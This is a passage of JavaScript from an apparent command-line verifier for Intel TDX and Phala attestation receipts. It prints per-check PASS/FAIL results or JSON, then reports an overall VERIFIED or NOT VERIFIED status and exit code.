    const verified = !!Object.keys(checks).length && Object.values(checks).every(Boolean);
    if (useJson) {
      const out = { format: fmt, verified, checks, receipt_id: receiptIdOf(fmt, bundle) };
      if (appraisal !== null) out.appraisal = appraisal;
      console.log(JSON.stringify(out));
    } else {
      const width = Math.max(...Object.keys(checks).map((k) => k.length));
      for (const [k, v] of Object.entries(checks)) console.log(`  ${k.padEnd(width)}  ${v ? "PASS" : "FAIL"}`);
      if (appraisal && appraisal.dcap) {
        const d = appraisal.dcap;
        console.log(`  tcb_status=${d.tcb_status} fmspc=${d.fmspc} qe=${d.qe_status} module=${d.tdx_module_id} engine=${d.engine}`);
      }
      const id = receiptIdOf(fmt, bundle);
      if (fmt === "phala_aci_attestation") {
        const host = opts.hostname ?? bundle.hostname;
        console.log(`\n${verified ? "VERIFIED" : "NOT VERIFIED"} - Intel TDX attestation${host ? ` for ${host}` : ""}`);
      } else {
        console.log(`\n${verified ? "VERIFIED" : "NOT VERIFIED"}${id ? ` - receipt ${id}` : ""}${fmt === "phala_aci" && bundle.model ? ` for model ${bundle.model}` : ""}`);
      }
    }
    process.exit(verified ? 0 : 1);
  } catch (exc) {
    if (useJson) console.log(JSON.stringify({ format: null, verified: false, checks: {}, receipt_id: null }));
    else console.error(`NOT VERIFIED - ${exc.message}`);
    process.exit(1);
  }
}
